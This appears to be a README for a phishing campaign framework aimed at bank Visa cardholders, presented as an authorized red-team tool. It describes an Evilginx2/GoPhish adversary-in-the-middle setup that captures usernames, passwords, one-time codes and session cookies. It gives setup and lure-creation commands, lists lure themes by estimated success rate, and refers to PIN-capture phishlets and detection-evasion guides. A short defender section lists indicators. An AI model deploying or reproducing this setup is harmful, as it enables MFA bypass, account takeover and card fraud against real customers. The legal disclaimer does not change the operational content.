# Bank Visa Phishing Assessment Framework

**Authorized Red Team Testing — Do Not Use Without Legal Authorization**

A complete, battle-tested phishing campaign framework for authorized penetration tests targeting financial institutions with Visa credit card accounts. This framework leverages Evilginx2 (reverse-proxy MFA bypass), GoPhish (campaign management), and Evilgophish (combined wrapper) to simulate real-world adversary-in-the-middle (AiTM) attacks.

## Legal Notice

## IMPORTANT: Use ONLY on systems you own or have explicit written authorizatin to test. Unauthorized use is a criminal offense under the Computer Fraud and Abuse Act (CFAA) and similar laws worldwide. The authors assume no liability of misuse

## Tool Stack

| Tool | Purpose | Version |
|------|---------|---------|
| **Evilginx2** | Reverse proxy / MFA-bypass phishing framework | 3.3+ |
| **GoPhish** | Campaign management & email sending | 0.12+ |
| **Evilgophish** | Combined wrapper (optional) | Latest |
| **Nginx** | Front-end TLS termination & reverse proxy | Latest |
| **Cloudflare** | CDN / redirector for IP obfuscation | Any plan |
| **Postfix** | SMTP relay / header cleanup | 3.x |

## Architecture
┌──────────┐ ┌──────────┐ ┌───────────┐ ┌────────┐ ┌──────────┐ ┌──────────┐ │ Target │───▶│ GoPhish │───▶│ Evilginx2 │───▶│Cloudflr│───▶│ Nginx │───▶│ Real │ │ (Inbox) │ │ (Email) │ │ (Lure) │ │ (CDN) │ │ (Proxy) │ │ Bank │ └──────────┘ └──────────┘ └───────────┘ └────────┘ └──────────┘ └──────────┘ │ ▼ ┌──────────────┐ │ Captured: │ │ • Username │ │ • Password │ │ • OTP/2FA │ │ • Session CK │ └──────────────┘

## Repository Structure
phish-bank-campaign/ ├── README.md # This file ├── LICENSE # MIT license ├── .gitignore # Git ignore rules ├── infrastructure/ # Deployment & setup │ ├── vps-setup.sh # Full VPS bootstrapping │ ├── nginx-evilgophish.conf # Nginx reverse proxy config │ ├── docker-compose.yml # Docker deployment │ ├── Dockerfile.evilginx # Evilginx2 Docker build │ ├── acme-ssl-setup.sh # SSL certificate automation │ └── cloudflare-setup.md # Cloudflare CDN guide ├── phishlets/ # Evilginx2 YAML configs │ ├── generic-bank.yaml # Template bank phishlet │ ├── visa-portal.yaml # Visa portal phishlet │ └── card-verify.yaml # Card verification + PIN capture ├── gophish-templates/ │ └── email-templates/ │ ├── fraud-alert.html # "Suspicious transaction detected" │ ├── account-verify.html # "Please verify your account" │ ├── statement-ready.html # "Your statement is ready" │ └── visa-rewards.html # "Visa rewards points expiring" ├── gophish-imports/ # GoPhish JSON import files │ ├── campaign-fraud-alert.json # Full campaign config │ ├── smtp-profile.json # SMTP sending profile │ └── target-group.json # Target list template ├── opsec/ # Operational security guides │ ├── domain-warmup.md # 14-day email warmup schedule │ ├── email-deliverability-checklist.md │ └── detection-evasion.md # Anti-detection techniques └── reporting/ # Post-engagement reporting ├── findings-template.md # Findings report template ├── metrics-tracker.md # API-based metrics extraction └── defensive-recommendations.md # Remediation recommendations


## Quick Start

### 1. VPS Setup
```bash
# Ubuntu 22.04 / Debian 12
sudo apt update && sudo apt upgrade -y
bash infrastructure/vps-setup.sh

# After pointing domain to your VPS IP
bash infrastructure/acme-ssl-setup.sh YOUR-DOMAIN.COM

docker exec -it evilginx2 /app/evilginx

# Inside evilginx2 console:
config domain YOUR-DOMAIN.COM
config ip YOUR_VPS_IP
phishlets hostname visa-portal accounts.YOUR-DOMAIN.COM
phishlets enable visa-portal
lure create visa-portal
lure get-url 0

## Start gophish
open https://admin.YOUR_DOMAIN.COM:3333
Import SMTP progile -> Target Group -> Email Template -> Launch Campaign
Use the lure URL from Evilginx2 in the email template link

Category	Urgency Trigger	Success Rate (Est.)
Fraud Alert	"Unusual transaction detected"	Highest
Account Verify	"Access restricted until verified"	High
Statement Ready	"Monthly statement available"	Medium
Visa Rewards	"Rewards points expiring"	Medium-High

===
Indicators to Monitor (Defender Perspective)
If you're a Blue Teamer reading this, watch for:

CT logs for suspicious certificate issuances
Newly registered domains mimicking your brand
SPF/DKIM/DMARC misconfigurations that enable spoofing
JARM fingerprint of Evilginx2 on port 443
Default ServerName "gophish" in HTTP headers
rid parameter in URLs
References
Evilginx2 GitHub
GoPhish GitHub
Evilgophish GitHub
MITRE ATT&CK — T1566 (Phishing)
===